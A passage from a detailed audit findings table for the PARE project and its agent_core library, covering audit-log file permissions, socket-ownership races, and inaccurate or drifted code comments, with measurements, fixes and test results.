and the polkit grant is scoped to `subject.user === "pare"` and the two `power-off` action ids only (`:29-34`) — not reboot, suspend or hibernate, verified. FIX SHAPE (stop the clock): the repo already owns the right pattern for exactly this — `tests/test_risk_overrides_coverage.py` turns a hand-maintained config fact into a hard check. A test that parses `bench/systemd/pare-bench-status.service` for `--bind`/`--port` and asserts they agree with `ALLOWED_ORIGIN`, plus deriving `ALLOWED_ORIGIN` from the parsed args in `main()` rather than restating it at `:539`, converts the rule file's "re-read both" from a request to a gate. Severity **Low**: it needs an operator edit to become live, the bench is a single-purpose device, and nothing is mis-stated today. Step 7c-ii. | `deploy/polkit/50-pare-poweroff.rules:22-27` vs `bench/systemd/pare-bench-status.service:27-28`, `bench/status_server.py:539,556-558,639-640`, `tests/test_bench_status.py:415` | Low |
| S5 | **THE AUDIT LOG — THE TAMPER-EVIDENCE TRAIL — IS GROUP-WRITABLE AND WORLD-READABLE, WHILE THE SAME LIBRARY DELIBERATELY LOCKS DOWN THE CAPTURE STORE.** `agent_core/workers/audit.py:24` is `self._directory.mkdir(parents=True, exist_ok=True)` with no `mode=`, and `:29` is `with path.open("a", encoding="utf-8") as f:` with no mode — so both the directory and every daily `audit-YYYY-MM-DD.jsonl` take whatever the daemon's umask gives. MEASURED on the audited host, not predicted: `drwxrwxr-x 775 edible:edible /home/edible/.local/share/pare/audit` and its log files `-rw-rw-r-- (0664)`. **GROUP-WRITABLE is the half that matters and the half the reviewer missed:** the audit log is what an auditor relies on to reconstruct what was dispatched and approved, and at `0664` a group member can rewrite it. **WORLD-READABLE IS CORRECTED HERE BY MEASUREMENT — the mode says it, the path refuses it.** The traversal chain measured 2026-11-26 is `/home` `755` -> **`/home/edible` `750`** -> `.local` `775` -> `.local/share` `775` -> `pare` `775` -> `audit` `775`: other has NO `x` on `$HOME`, so no second user can reach the directory at all, whatever the files' own `0664` says. The `args` payload (a verbatim deep copy of tool arguments, see W17) is therefore exposed to the GROUP only. The finding stands on the group-write half; the world-read half is unreachable today and is not claimed. **THE CONTRAST IS THE DIAGNOSTIC, and it is in the same installed package:** `agent_core/capture/store.py:91-94` sets `root.mkdir(parents=True, exist_ok=True, mode=0o700)`, `root.chmod(0o700)` and `Path(db_path).chmod(0o600)` — the capture store, which holds the same class of data (tool results), is coded for owner-only isolation. The audit log, which is the evidentiary record, specifies nothing. No test pins it: `tests/` contains no assertion on the audit directory's or files' mode (`tests/test_register_tools.py:36` only redirects `cfg.audit_dir` to a tmp path; `tests/test_frida_wire_tier_e2e.py:55,74` replaces `AuditLog` with a mock that never touches disk). No operator-facing document states who may read it — `QUICKSTART.md:124-125` gives the format, the `PARE_AUDIT_DIR` variable and the default path, and says nothing about permissions; `DEPLOY.md` does not mention the audit log at all. FIX SHAPE: mirror `CaptureStore.open` — `mkdir(mode=0o700)` plus `chmod(0o700)` on the directory and `0o600` on each day's file — since the right pattern already exists eleven directories away in the same package. Severity **Low**: exposure needs a second local account ADDED TO GROUP `edible`, the daemon user's primary group is empty on the audited host (`getent group edible` → `edible:x:1000:`, re-measured 2026-11-26), `$HOME` is `750` so the world-read path is closed, and `$HOME/.local/share` is not a shared path. **REVIEWER'S F3 RE-FILED WITH MEASUREMENTS:** it predicted `0755`/`0644` from "typically umask 0o022" — the daemon's umask is `0o2`, the measured modes are `0775`/`0664`, and its conclusion "accessible to any user on the system" named only readability while omitting that the group can WRITE. Second dispatch running in which a reviewer with no shell substituted a predicted mode; see `rules/22`. Step 7c-iii. **FIXED 2026-11-28 in agent_core `v1.13.1`** (commits `c60cf97`, `97e12c4`); PARE's pin moved to `@v1.13.1` and the installed copy's `audit.py` was sha256-matched against the tagged repo file. All of this row's measurements were REPRODUCED before the fix rather than taken on trust: dir `775`, 19 files at `664`, `$HOME` `750`, `getent group edible` -> `edible:x:1000:` (still empty). The fix mirrors `CaptureStore.open` as this row prescribed, plus two things the row's fix shape did not cover. **ONE: `exist_ok=True` means `mode=` alone fixes nothing that already exists** -- without a `chmod` the finding would be closed in the code and open on every host that had already run. **TWO, and this was the real gap: `append` only ever touches TODAY's file**, so the first version of the fix left all 18 earlier day-files at `664` -- and the historical trail is precisely what an auditor reconstructs from, so the group-write exposure would have survived for everything except the current day. Found by running the repair against a COPY of the real directory and looking at the result instead of trusting it. `AuditLog.__init__` now tightens every existing `audit-*.jsonl`; a file it cannot chmod warns and does not prevent construction, because refusing to start would turn a permissions finding into an outage. **A JUSTIFICATION I GOT WRONG AND CORRECTED BY MEASUREMENT:** the first comment and test docstring said the `chmod` was needed because the umask masks `mkdir(mode=)`. It does not -- a umask only ever CLEARS bits, so `mkdir(mode=0o700)` yields `0o700` under umask `000`, `022` and `077` alike (measured all three). The absent `mode=` is what produced `0o775` (default `0o777` masked by umask `0o2`). Both now state the real reason, since the wrong one invites a reader to drop the `chmod` as redundant. Six tests, all verified failing first, asserting the PROPERTY (`mode & 0o077 == 0`, no group or other access) rather than the literal `0o700`/`0o600`, so tightening further does not break them while any widening does. Four mutants verified caught. Verified end to end against a copy of the live 19-file directory: `775`/`664` -> `700`/`600` on construction alone, all 19 byte-identical afterwards. agent_core 1186 passed / 2 skipped; PARE 785 passed with only its two pre-existing `pare_frida_mcp` import failures, unchanged from before the bump. **THE LIVE DIRECTORY IS LEFT TO SELF-REPAIR, BY THE OPERATOR'S DECISION (2026-11-28):** `~/.local/share/pare/audit` was still `775`/`664` when the fix landed and no daemon was running, so nothing had yet tightened it. Asked whether to remediate by hand, the operator declined on the grounds that they are the only user -- which is the same fact this row's Low severity already rests on (`getent group edible` -> `edible:x:1000:`, empty; `$HOME` `750`). The repair therefore runs on the next `AuditLog` construction, i.e. the next daemon start. No action outstanding; recorded so a later reader does not read a stale `775` as an unfixed finding. | `agent_core/workers/audit.py:24,29` (vs `agent_core/capture/store.py:91-94`) | Low |
| S6 | **THE SOCKET PATH HAS NO CROSS-PROCESS OWNERSHIP PROTOCOL: THE TUI GUARDS ITS UNLINK FOUR WAYS AND THE DAEMON UNLINKS WHATEVER IT FINDS, UNCONDITIONALLY.** `agent_core/daemon.py:53-54` is the whole of the daemon's claim on the path: `if socket_path.exists():` / `socket_path.unlink()` — no lock, no staleness test, no check that the thing being removed is dead. **THE CONTRAST IS THE DIAGNOSTIC, and it is the same file family:** `pare/tui/daemon_lifecycle.py:349-391` will not unlink until FOUR conditions hold — it holds `pare-spawn.lock` (`:310-316`), a fresh `connect()` was just refused (`:362`), `_not_a_socket` says the path is a socket (`:373`), and `_bound_in_kernel` says the kernel does not list it (`:375`) — and its comment at `:359-362` names the exact adversary it cannot constrain: "re-checked here, immediately before the unlink, because **a lock-less starter (the systemd unit) may have bound since our first probe**." The lock-less starter is `daemon.py:53-54`. One side of this interaction reasoned the problem through and took a lock; the other side takes no lock, and the lock the careful side holds binds only other TUI launches. MEASURED: no single-instance guard exists to make up the difference — `grep -rniE "flock|lockf|single.?instance|already running|pidfile"` over `agent_core/daemon.py` returns **nothing**. CONSEQUENCE, and it is the quiet kind: a second daemon start unlinks the live socket and binds its own, leaving the first daemon **alive, still listening on an unlinked inode, and invisible to every new client**. systemd will not restart the displaced process because the process is healthy (`Restart=always` watches exit, not reachability), so the operator sees a daemon that is "running" and a TUI that cannot reach it. **WINDOW, measured rather than asserted (synthesis, 2026-11-26):** the daemon's unlink runs after interpreter start, imports and agent construction — `.venv/bin/python -I -c "import agent_core.daemon, pare.agent"` is **0.44-0.45s** over three runs, so the interval in which a starting daemon has not yet displaced the incumbent is ~half a second. That is four orders of magnitude wider than the check-to-unlink window on the TUI side, which is two adjacent syscalls. **The reviewer filed the microsecond window as Medium and did not look at the half-second one**; both are absorbed here, because they are two halves of one defect — no shared ownership protocol — and one fix (a lock the daemon also takes, or an ownership/inode check before unlink) closes both. **REACHABILITY, stated so this is not read as live:** the normal paths are each guarded. systemd gives the unit single-instance semantics, so `systemctl --user restart` stops before it starts; the TUI only spawns after a probe failed AND re-probes under the lock AND defers to `_wait_for_starting_daemon` whenever `_bound_in_kernel` is True (`:376-379`), which correctly covers the bound-but-not-yet-listening window `daemon.py:56-62` documents. What is NOT guarded is a daemon started outside those paths — a hand-run `pare-daemon`, a second supervisor, or a packaging change that drops the unit's single-instance assumption — plus the TUI's residual two-syscall window. Hence **Low**: no live exposure on the audited host today, and the defect is the absent protocol rather than a reachable bug. Same shape as S5 (a library locking one store down and leaving its sibling open) and W19 (a per-channel model beside a global one): **the careful half of a pair is the evidence that the careless half is not a considered choice.** FIX SHAPE (stop the clock): do not widen the TUI's guard — it is already the strict side. Have the daemon take the same `pare-spawn.lock` around its unlink-and-bind, so the two agree by construction rather than by timing, and assert the relationship in a test (a second `serve()` against a live socket must fail or wait, never displace). Step 3d; `daemon.py:53-54` is NOT cited by S3, which covers `:52` and `:62-67` — access control, not ownership. | `agent_core/daemon.py:53-54` (vs `pare/tui/daemon_lifecycle.py:310-316,359-379`) | Low |

## W — docs vs code

| # | Finding | Where | Severity |
|---|---|---|---|
| W1 | The :63 comment on `except NotConfigured` — "cannot happen given the guard above" — is false. The guard (:55, `if not url: return [...]`) rejects only a FALSY url, so a slash-only value (e.g. `PARE_ARCTICBASE_URL=///`) passes it and reaches `client = ArcticBaseClient(url, timeout=_PROBE_TIMEOUT)` :59, built OUTSIDE the :60 try; the constructor (pare/arcticbase.py:70–74) does no I/O and no raise — `(base_url or "").rstrip("/")` (:72) leaves `_base` empty — so the raise happens later, inside the try: `client.health` (arcticbase.py:104–108) → `_request("GET", "/health")` (:105) → `_api` (arcticbase.py:78–86) → `if not self._base: raise NotConfigured(...)` (:79–85), which propagates out of `asyncio.to_thread` (:61) and is caught by the very handler the comment says is dead — `except NotConfigured as exc:` :63 → the informative `not configured: {exc}` line :64. No crash, no traceback, no silent swallow; the except ordering is correct (NotConfigured is a child of ArcticBaseError — arcticbase.py:49 vs :45 — and the child clause :63 precedes the parent :65). Impact is a misleading comment only: for a set-but-blank-stripping URL the operator is told "not configured" when a URL WAS set — confusing, not harmful; hence [W][Low], and not the speculative-future-drift class (the comment affirmatively asserts "cannot happen" of PRESENT code, and a concrete reachable input falsifies it — contrast the dispatch-14 close_fds F1, flipped out as future drift). Derived from p5:10, whose within-file verdict was "consistent" (evidence :55) — the within-file evidence was true and incomplete; synthesis chain-following into pare/arcticbase.py overturned it. Filed by subagent dispatch 19 task 1 (p5:10); synthesis re-adjudicated CONFIRMED 2026-11-19 by ranged reads (health.py:46–77; arcticbase.py:45–86, :104–108). | `pare/commands/health.py:63` (+ `pare/arcticbase.py:70–86`) **FIXED 2026-11-29 in `0b1d687`.** Re-measured first: `ArcticBaseClient('///')` leaves `_base` empty and `client.health()` raises `NotConfigured`, so the handler the comment called impossible is exactly what a slash-only URL reaches. The comment now says REACHABLE and names the input, and records that the clause ordering must stay (NotConfigured is a subclass of ArcticBaseError, so it has to precede it) -- which the old one-liner did not say and which is the thing a reader might otherwise "tidy". | Low |
| W2 | The :135–137 comment — "Resolved BEFORE the unload: the worker is gone from status() afterwards, and the copy that depends on it describes what the unload just did" — is false on its first clause. `status()` (manager.py:283–298) iterates `self._registry.all()` (:285) and builds a row per spec (`loaded` from `is_loaded` :280–281, `tool_count` from `self._loaded`, `transport=spec.transport` :290); `_unload_locked` (manager.py:534–568) removes the executor entry (:545), the pool spec (:546), the loaded-map entry (:547) and the reachable flag (:549) — and never touches `_registry` (nor does `_fail`'s load-rollback, :506–510) — so after an unload the worker is STILL listed (loaded=False, tool_count=0, transport set), and `_transport_of` (worker.py:190–196) would return the identical value if called post-unload. The ordering is redundant, not required; only the stated rationale is wrong, and the code is harmless (a hypothetical future manager that DID drop the spec from the registry on unload would degrade the post-resolve to None → the remote wording, which per the :186–188 docstring over-warns — the safe direction). Contrast: the adjacent reload-branch comment (:142–145) IS accurate — reload's unload-half-failure result (manager.py:584–587) omits tool_count → the dataclass default 0 (:111) and discards the unload half's `removed` count (:545), so the pre-call snapshot at worker.py:146–147 is genuinely needed there. Same class as W1: a comment affirmatively asserting present code behavior, falsified by a direct read of that code, with harmless code underneath — not the speculative-future-drift class. Derived from p5:17, whose mechanical verdict was "consistent" — the within-file evidence (the code's ordering) was true; synthesis's cross-file read of manager.py falsified the comment's stated reason. Filed by subagent dispatch 26; synthesis re-adjudicated CONFIRMED 2026-11-21 by ranged reads (worker.py full file; manager.py:103–115, :280–300, :492–530, :534–568, :570–597). | `pare/commands/worker.py:135–137` (+ `agent_core/workers/manager.py:283–298, 534–568`) **FIXED 2026-11-29 in `0b1d687`.** Re-verified against the INSTALLED manager: `_unload_locked` contains no reference to `_registry`, and `status()` iterates `_registry.all()`, so an unloaded worker is still listed. The comment now gives the true reason (the copy describes what the unload just did), states that the ordering is REDUNDANT here and kept for symmetry with the reload branch where it is genuinely required, and records that it is the safe direction anyway. | Low |
| W3 | The :169–171 comment — "a realistic spawn_failed message (a stale `command:` path in workers.yaml, spec 8.4) is well over 100 chars on its own" — is contradicted by measurement. For exactly that case the production chain is raw end-to-end: the mcp stdio spawn (mcp/client/stdio/__init__.py:124–130) raises FileNotFoundError before the task group that opens at :182, and its `except OSError:` handler (:131–137) re-raises the original unmodified → agent_core/workers/client.py:162–169 re-raises raw → `MCPClientPool._own` stores it raw (client_pool.py:298–299) → `connect` wraps ONLY a BaseExceptionGroup and otherwise does `raise exc` raw (:426) → the risk pool's connect is a pure delegate (risk_pool.py:307–311) → `_load_body`'s `except FileNotFoundError` calls `_fail(name, "spawn_failed", str(exc))` (manager.py:403–405) → stored VERBATIM (`self._errors[name] = message`, manager.py:515) → that is exactly what `status()` surfaces as `last_error` (:295). The production message is therefore `str(FileNotFoundError)` = `[Errno 2] No such file or directory: '<path>'` = 93 (static, workers.yaml:79) / 91 (mitm, :97) / 92 (frida, :57 — currently commented out) chars for the current workers.yaml paths; 91/89/90 for spec 8.4's original /home/edible/Projects/PARE/.venv/bin/... paths — ALL under 100. The class-prefixed form exists only in two code paths the stale-path case never reaches: the BaseException rollback (manager.py:370–374, `f"{type(exc).__name__}: {exc}"` — a plain FileNotFoundError is an Exception, caught at :403 first) and the non-FNE `describe_failure` branch (:406–417); with the prefix (+18) it would be 109–111 chars, but it is not produced for this case. The 114-char class-prefixed fixture in tests/test_worker_command.py:184–186 (docstring :177–183, "114 chars on its own") is exactly that unreachable form — the test pins the footer behavior correctly, but its fixture value does not occur in production for the case it purports to model. The footer's design is UNAFFECTED: the cell clips to the error's class (~22 chars — dispatch-15 established ruling: eight columns share render_table's 100-char row budget), so a 91–93-char message still never shows the path in a cell, and the un-clipped footer (:176–180, emitted only when at least one worker has an error) remains the only place the full string appears in /worker list's output — only the quantitative rationale is wrong, no code impact. Derived from p5:21, whose mechanical verdict was cannot_tell_from_this_file (correct within the file); synthesis's cross-file chain trace + python len() measurement resolved it as contradicted. Filed by synthesis dispatch 26; verified 2026-11-21 by ranged reads (worker.py full file; the chain files above; workers.yaml:55–102) with measurements re-run at persistence time. | `pare/commands/worker.py:169–171` (+ `agent_core/workers/manager.py:403–405, 515`) **FIXED 2026-11-29 in `0b1d687`, BY REMOVING THE NUMBER RATHER THAN CORRECTING IT.** Re-measured against the current workers.yaml: the production `str(FileNotFoundError)` is 91-93 chars, under the budget, confirming this row. A corrected figure would rot at the next path change or budget change, and the footer's justification never needed one: what matters is that the CELL clips and the footer does not, which holds at any message length. The comment now says that, and records what the old figure got wrong so the claim is not reintroduced. NOTE the row's other observation stands and is NOT fixed here: the 114-char fixture in `tests/test_worker_command.py` is the unreachable class-prefixed form, so the test pins the footer correctly against a value production does not produce for that case. | Low |
| W4 | The :60–62 docstring rationale — "Never raises because this runs inside the worker sweep loop: an exception here would take worker liveness down with it, so the heartbeat would have broken the daemon it exists to report on." — is false at HEAD. The "never raises" property itself is TRUE and is enforced in-file: the try at :73 wraps every effect (the conditional `ensure_workbench` :75 and the `upsert` :77–79); the `except Exception` handler records `last_error` (:81), resets `_ensured` so the next beat re-ensures (:84), and returns False (:85); the success path resets `last_error`, stamps `last_beat_at`, and returns True (:86–88). What is false is the stated reason: at HEAD the call site is agent.py:311–319 — `beat` is invoked via `asyncio.to_thread` (:313–315) inside its own belt-and-braces `try` whose `except Exception` (:316–319) logs "heartbeat write failed" (the comment there says it all: "Heartbeat.beat swallows its own errors; this is belt and braces so a bug there cannot stop worker probing" :317–318), and that call is itself wrapped by the `_sweep_loop` body's catch-all `except Exception` (:292), which logs "sweep/heartbeat failed; continuing" (:295) and sleeps `BEAT_INTERVAL_SECONDS` and probes again (:296). A raise out of beat() would therefore be caught twice and worker probing would continue on the next interval; the only exception that stops the loop is `asyncio.CancelledError`, re-raised at agent.py:290–291 (and :306–307 inside `_sweep_and_beat`) — the shutdown path. The rationale is the stale half of a true property: the in-file try is what actually guarantees "never raises" to callers; the sweep-loop hazard the rationale invokes does not exist at the call site. Same class as W1/W2/W3: a comment affirmatively asserting present code behavior, falsified by a direct read of that code, harmless code underneath — not the speculative-future-drift class (the assertion is about the present call chain, and two in-repo catches falsify it). Derived from p5:21 (source :61), whose raw verdict was cannot_tell_from_this_file (correct within the file); the subagent resolved it "consistent" citing agent.py:316–319 as support — the very catches that falsify the rationale (its own p5:19 line cites the same belt-and-braces correctly as corroborating the "never raises" property); synthesis re-adjudicated CONTRADICTED — the first synthesis-side flip INTO a finding (the two prior synthesis-side flips, app.py :684 and daemon_lifecycle close_fds, both moved leads OUT of findings; W3 was filed by synthesis from a lead the subagent had left cannot_tell). Filed by synthesis dispatch 28; verified 2026-11-22/23 by ranged reads (heartbeat.py full 88 lines; agent.py:262–331; health.py:102–117; spec doc :420–484). | `pare/heartbeat.py:60–62` (+ `pare/agent.py:292–295, :316–319`) **FIXED 2026-11-29 in `0b1d687`.** Re-verified by measurement, not by reading: with `beat` raising, `_sweep_and_beat` still returns True and probing continues, so the two catches this row names do exist and the rationale is false. The docstring now attributes the guarantee to the in-file `try` that actually provides it and states that the call-site and sweep-loop guards make this defence in depth rather than the last line of it -- the old reason was the kind that makes a later reader afraid to touch correct code. **AND THE RE-READ FOUND A HOLE W19 HAD JUST OPENED, FOUR LINES AWAY:** the payload is built OUTSIDE that `try`, which was harmless while it was literals and dict lookups, and W19's `list(active_slugs)` raises TypeError on a non-iterable -- moving a raise outside the only thing protecting the sweep loop. Not reachable from `_active_slugs`, which always returns a list, but "never raises" is a contract the sweep loop is written against and does not hold conditionally on its callers. The `try` now opens before the payload; verified RED (`beat(active_slugs=5)` raised) and the docstring was updated to match. This is the batch-level re-read rule earning its keep on the first batch. | Low |
| W5 | The docstring promises "the parsed dict, or an error-shaped dict (`{"error": True, "summary": ...}`) on a transport error or non-JSON result" (`:36-39`); the return is `json.loads(result_text(result))` (`:52`) guarded only by `except (json.JSONDecodeError, ValueError)` (`:53`). Valid non-OBJECT JSON therefore parses successfully and returns a `list`/`str`/`int`/`None` — the docstring's contract is narrower than the code's behaviour. Callers then do `data.get("error")` (`frida_views.py:21/:34/:57`) → `AttributeError`. ONE finding across all call sites, not one per site. LOW, not the subagent's Medium, on two MEASURED grounds: the failure is loud and contained (`agent_core/daemon.py:167-173` catches `Exception` from any handler, logs it, and writes an `ErrorMessage` — the daemon keeps serving), and the SHIPPED worker cannot produce it (`pare-frida-mcp/src/pare_frida_mcp/tools.py:26-36` — `_ok`/`_err` both `json.dumps` a dict). It needs a non-conforming worker, reachable only because the frida worker is `streamable_http` to a remote endpoint. Dispatch 43. | `pare/commands/_frida.py:52` (vs its docstring `:36-39`) **FIXED 2026-11-29 in `0b1d687` BY CHANGING THE CODE, NOT THE DOCSTRING** -- and the choice is the substance of the fix. The docstring states the contract the three `frida_views.py` call sites are written against, so narrowing it to match the code would have documented the bug and left their `data.get("error")` AttributeError in place. `call` now returns an error-shaped dict naming the offending type when the parsed JSON is not an object. Six tests, five verified RED across array/string/number/null/boolean, plus a passthrough test (including an envelope with its own `error` key) so a constant error dict cannot pass. | Low |
| W6 | Per-launch channel ids are minted `strftime("cli-%Y%m%d-%H%M%S")` / `"tui-%Y%m%d-%H%M%S"` — local wall clock, one-second granularity, no entropy — while `cli.py:39` asserts unconditionally that "Each pare-cli invocation gets its own channel". MEASURED: 2000 calls inside one second return exactly ONE distinct id (cli); 500 calls return one (tui). CONSEQUENCE CHAIN, verified by the dispatch-47 subagent: `agent_core/daemon.py:102-103` resolves the id and calls `channels.get_or_create`; `ChannelStore` replays an existing transcript on first access (`agent_core/channels.py:5-7`, and `if history_path.exists(): self._replay_into(conv, history_path)` at `:61-62`); the minted id passes `_CHANNEL_ID_PATTERN` (`:22`) so no `cli-default` fallback masks the collision; and a long-lived daemon serves both sessions one cached `Conversation` (`:49-50`). Two same-second launches therefore SHARE a channel — the second opens with the first's conversation replayed in, and both append to one `history.jsonl` — which is precisely the cross-session context leak `cli.py:41-43` says the function exists to prevent. LOW: a human cannot launch twice inside a second, so the ordinary path is safe by an ASSUMPTION about launch spacing rather than by any check. Fix: sub-second entropy at both sites. NOTE `pare/tui/app.py` WAS CLOSED WITH ZERO FINDINGS (dispatches 6–9), so this is a live defect in a file the audit already signed off — see the Inventory quality section. Dispatch 47. **FIXED 2026-11-28 in `6ac830b`** at both sites, with `secrets.token_hex(4)` appended after the timestamp. `token_hex` rather than a counter or a pid, and the reason is specific to this finding: a counter resets with the process, and two `pare-cli` launches ARE two processes, so a per-process counter collides for precisely the case being fixed. **THE FIX HAD A TRAP THE ROW DOES NOT MENTION:** an id that fails agent_core's `_CHANNEL_ID_PATTERN` (`^[A-Za-z0-9_-]+$`, verified against the installed copy) is REPLACED by the `cli-default` fallback — the very shared channel this finding is about — so entropy in any character outside that class would have made the leak unconditional instead of same-second. A test asserts the installed `validate_channel_id` directly rather than copying its regex. **A PRE-EXISTING TEST HAD TO CHANGE, AND ITS DOCSTRING WAS THIS FINDING IN MINIATURE:** `test_new_channel_id_format` pinned `re.fullmatch(r"cli-\d{8}-\d{6}")` with the rationale "so each launch is unique" — a format assertion carrying a uniqueness claim the format alone never delivered. The control was kept, not deleted: the readability/sortability contract it can honestly assert stays (prefix matched, entropy width matched loosely, since the width is the fix's business), and the uniqueness claim moved to the test that actually measures it over 2000 same-second calls. | `pare/cli.py:44` AND `pare/tui/app.py:48` | Low |
| W7 | The docstring's flock sentence fails in TWO independent ways with DIFFERENT fixes, which is why it is filed as one finding with two halves. **(a) Mechanism — wrong when written and still wrong.** The sentence says "the TUI cannot open the capture store itself — the daemon holds an exclusive flock on it". The flock is on a SIDECAR: `lock_path = pare_dir / "daemon.lock"` (`capture_store.py:84`), `fcntl.flock(fh.fileno(), fcntl.LOCK_EX \| fcntl.LOCK_NB)` (`:87`), while the store itself is `CaptureStore.open(db_path)` (`:64`). It is taken only under `if is_project:` (`:67-69`), so a non-project cwd resolving to the XDG fallback (`agent_core/capture/project.py:19-20`, `return fallback, False`) gets NO lock at all. And an advisory flock on a sidecar file stops only another process that also calls `_take_lock` — the error text says exactly that, "another PARE daemon holds {lock_path}" (`:90-93`) — so it cannot prevent a TUI process from opening the db. CORROBORATED BY THE AUDIT'S OWN SEEDS: `established_context.md:36` and `:2258` both already recorded the lock as being on `.pare/daemon.lock`. **(b) Citation drift — it was EXACTLY ACCURATE when written.** Resolved from git by synthesis (the subagent's shell was denied and it correctly marked the point UNVERIFIED rather than guessing): the docstring was introduced in `f5a44bf`, and at that commit `pare/capture_store.py:59-69` was `_take_lock` IN FULL — `def` at `:59`, `lock_path` at `:60`, the flock at `:63`, the `RuntimeError` through `:69`. Ordinary editing has since moved the function to `:83-94`, so `:59-69` now lands inside `resolve()`, showing the lock CALL (`:69`) but neither the flock (`:87`) nor its target (`:84`); a reader who follows the citation never learns what is locked. The sentence's FIRST half is accurate: no TUI code path opens a store (the only `capture_store` string in `pare/tui/` is a docstring mention at `app.py:106`; the TUI logs via `await self._daemon_session.send(msg)`, `panes/uart.py:467`). LOW — documentation only, no code impact, and the behaviour the sentence exists to justify is correct. FIX: name the mechanism and DROP the line numbers; correcting `:59-69` to `:83-94` only resets the clock until the next edit of `capture_store.py`. Half (a) is the W1/W2/W4 class; half (b) is the rotting-literal class filed as D1. Dispatch 49 — the FIRST dispatch generated with the fixed `mkbrief`, and this finding came from a RECOVERED `quote_mismatch` lead. | `pare/protocol.py:16-18` (+ `pare/capture_store.py:64, :67-69, :84, :87`) **FIXED 2026-11-29 in `0b1d687`, BOTH HALVES, AND THE LINE NUMBERS ARE GONE RATHER THAN CORRECTED** as this row prescribes. The docstring now says what is true -- no TUI code path opens a capture store, the TUI sends this message and the daemon owns every store write -- and records all three ways the flock sentence was wrong: the lock is on a sidecar (`.pare/daemon.lock`), it is taken only for a project cwd so a non-project launch gets none, and an advisory flock stops only another process that also asks for it. The mechanism is named with no citation, so half (b)'s drift cannot recur. | Low |
| W8 | EVERY cross-repo line citation into the WORKER KIT was EXACT WHEN WRITTEN and has since drifted 4 lines. Swept for that pattern, not the instance: exactly two exist and both are broken. **SCOPE CORRECTED by dispatch 51:** this row originally read "every cross-repo line citation in `pare/`", which is false — 26 citations into `agent_core` are also cross-repo and 21 of them are still exact (W9). The measurement here was only ever over citations into `pare-hardware-mcp`. **Instance 1** (`pare/tui/sources/base.py:12` → `tools.py:194-198`, written PARE `4f000f7` 2026-09-18): at worker `d4aec5d` the `_ok` return began at line **194** — exact. It drifted `2009760`→:195, `a6bbe7e`→:197, `f99af82`→:198, unchanged at worker HEAD `34dcda3`; today the return is `:198-202` and `:194-198` lands on an unrelated `limit_applied` comment. The block REPRODUCED at `base.py:14-18` still matches character-for-character, so the content is right and only the coordinates are wrong. **Instance 2** (`pare/tui/panes/uart.py:5` → `tools.py:181-186`, written PARE `b8316b8` 2026-09-19) — FOUND BY SYNTHESIS outside dispatch 50's file, and worse: the comment it points at began at worker line **181** (exact), drifted →:182→:184→:185, and now occupies `:185-191`, so the cited span STRADDLES A BOUNDARY — `:181-184` is an unrelated `console_close`/`_err` comment and only `:185-186` is the intended content, truncated mid-sentence; a reader following it lands on the wrong comment first. The comment also grew from 6 lines to 7, so the span's LENGTH is wrong as well as its offset. **`pare/tui/panes/uart.py` IS A CLOSED FILE** (dispatches 10–13, where A2 was filed) — the second time a cross-file sweep has found a live defect in a signed-off file, after W6's second site in `pare/tui/app.py`. NOT folded into W7, deliberately: W7's primary defect is a mechanism claim that was wrong when written, and its citation is INTRA-repo — one commit stream, where a single change can move both sides together and a reviewer of that change can see both. W8 has no wrong claim at all (both quoted contents remain accurate) and NO COMMIT IN EITHER REPO CAN KEEP THEM IN SYNC: the worker's own history shows four separate unrelated changes each silently invalidating a PARE docstring, and no CI in either repo could catch it. FIX: drop the line numbers at both sites, keep the reproduced content (which is self-identifying), and name the function instead. Do NOT renumber to `:198-202` and `:185-191` — that only resets the clock, and this clock has already run down twice. The rotting-literal class the audit files as D1. Dispatch 50. | `pare/tui/sources/base.py:12` AND `pare/tui/panes/uart.py:5` (both → `pare-hardware-mcp/src/pare_hardware_mcp/tools.py`) **FIXED 2026-11-29 in `141ac60`.** Both sites name the function and drop the span, as this row prescribes; neither was renumbered. **THIS ROW IS HALF WRONG ON ITS KEY CLAIM, AND THAT MATTERS BECAUSE THE FIX RESTS ON IT.** It says both quoted contents "remain accurate" and only the coordinates are wrong. Re-verified against worker HEAD `34dcda3`: TRUE for instance 1, character-for-character. FALSE for instance 2 -- `uart.py` quoted "`dropped` counts only bytes evicted" and "`capture_gaps` exists so", while the worker now reads "only ever counts" and "is the other half: any suspension whose recorded cursor position falls inside the window just returned". The worker's comment had GAINED the precise definition of which gaps are included, so the CONTENT had drifted too, not just the line numbers. Writing "reproduced here" would therefore have introduced exactly the error W16 was filed for. The quotation is synced to the worker's current text, and both sites now state that the worker's source is authoritative and the copy can only lag it -- the honest claim once content has been shown to drift. Found by the batch re-read rule, not by the row. | Low |
| W9 | FIVE citations into installed `agent_core` are stale, ALL FIVE were EXACT WHEN WRITTEN, and ONE ONE-LINE COMMIT broke all five. Sites: `pare/tui/widgets/approval.py:34` → `agent_core/workers/risk_pool.py:409-414`; `approval.py:37` → `risk_pool.py:481-482`; `tests/test_tui_approval.py:14` → `risk_pool.py:414`; `tests/test_tui_approval.py:204` → `risk_pool.py:481-482`; `pare/agent.py:515` → `agent_core/agent.py:147`. Verified against installed 1.13.0: `:409-414` is tool-discovery meta-commentary (`:410` "No `or {}` here, deliberately.") and the real gate is `risk_pool.py:513-521`; `:481-482` is the artifact refusal string (`f"set artifact_drive_id in workers.yaml to "`) and the real critical re-check is `risk_pool.py:586-587`; `agent.py:147` is `) -> AsyncIterator[object]:`, the signature tail of `handle_command` — which `raise NotImplementedError`s — while the real no-op `handle_other` is `def` at `:152`, `pass` at `:161`, so that cite now names the OPPOSITE of what it claims. **Exact-when-written PROVEN, not inferred** (synthesis has git on `/mnt/secondary/projects/agent_core`; the reviewer did not): `approval.py` was written at PARE `e89b141` 2026-09-18 and `pare/agent.py:515` at `fef1576` the same day, both under pin `@v1.10.0`, and at v1.10.0 `:409-414` is the decision gate verbatim, `:481-482` is the re-check verbatim, `:414` is the session-approved condition verbatim and `:147` is `async def handle_other(...)` verbatim. All four spans still held at v1.11.0 and all four broke at v1.12.0. **THE BREAKING COMMIT IS `49ba3bc` (2026-10-06, "build: require agent_core v1.12.0 (artifact_host field)"), whose entire diff is `pyproject.toml | 2 +-` — one line, `@v1.11.1` → `@v1.12.0`.** This REVERSES the reviewer's Q-A ruling that a versioned dependency is a LESSER hazard than W8 because the break is "a single reviewable pin-bump commit": the commit is reviewable in the letter and useless in effect, since nothing in a one-line pyproject diff can surface five stale docstrings in three other files, and the message names an unrelated field. The break is invisible from BOTH sides — the agent_core commit never touches PARE, the PARE commit never touches the citing files — so the hazard is EQUAL to W8's and in one respect worse: the causing diff looks trivially safe and passes review by construction. **Census, so the fix is not over-scoped:** 26 